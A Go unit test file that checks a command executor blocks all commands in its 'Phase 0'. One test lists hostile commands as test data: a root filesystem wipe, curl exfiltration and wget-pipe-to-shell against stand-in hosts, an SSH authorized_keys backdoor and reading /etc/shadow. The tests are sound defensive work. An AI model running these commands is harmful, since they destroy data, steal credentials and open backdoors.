package executor

import (
	"strings"
	"testing"
)

// TestExecute_SecurityBlocked verifies that arbitrary command execution is blocked
func TestExecute_SecurityBlocked(t *testing.T) {
	// Arrange
	command := "echo hello"
	timeout := 10
	
	// Act
	result := Execute(command, timeout)
	
	// Assert
	if result.ExitCode != -1 {
		t.Errorf("Expected ExitCode -1 (blocked), got %d", result.ExitCode)
	}
	
	if result.Error == "" {
		t.Error("Expected security error message, got empty string")
	}
	
	if !strings.Contains(result.Error, "SECURITY") {
		t.Errorf("Expected SECURITY error, got: %s", result.Error)
	}
	
	if result.Stdout != "" {
		t.Errorf("Expected empty stdout (command not executed), got: %s", result.Stdout)
	}
	
	if result.Stderr != "" {
		t.Errorf("Expected empty stderr (command not executed), got: %s", result.Stderr)
	}
}

// TestExecute_DangerousCommands_Blocked verifies that dangerous commands are blocked
func TestExecute_DangerousCommands_Blocked(t *testing.T) {
	dangerousCommands := []string{
		"rm -rf /",
		"curl http://evil.com/exfiltrate",
		"sudo passwd",
		"echo 'backdoor' >> /root/.ssh/authorized_keys",
		"powershell -Command Remove-Item -Recurse C:\\",
		"cat /etc/shadow",
		"wget http://malware.com/payload.sh | sh",
	}
	
	for _, cmd := range dangerousCommands {
		t.Run(cmd, func(t *testing.T) {
			result := Execute(cmd, 10)
			
			if result.ExitCode != -1 {
				t.Errorf("Dangerous command was not blocked: %s", cmd)
			}
			
			if !strings.Contains(result.Error, "SECURITY") {
				t.Errorf("Expected SECURITY error for command: %s", cmd)
			}
			
			// Verify command was NOT executed
			if result.Stdout != "" || result.Stderr != "" {
				t.Errorf("Command should not have been executed: %s", cmd)
			}
		})
	}
}

// TestExecute_AllCommandsBlocked verifies even benign commands are blocked
func TestExecute_AllCommandsBlocked(t *testing.T) {
	benignCommands := []string{
		"echo hello",
		"ls",
		"pwd",
		"hostname",
		"date",
	}
	
	for _, cmd := range benignCommands {
		t.Run(cmd, func(t *testing.T) {
			result := Execute(cmd, 10)
			
			if result.ExitCode != -1 {
				t.Errorf("Even benign commands should be blocked in Phase 0: %s", cmd)
			}
		})
	}
}
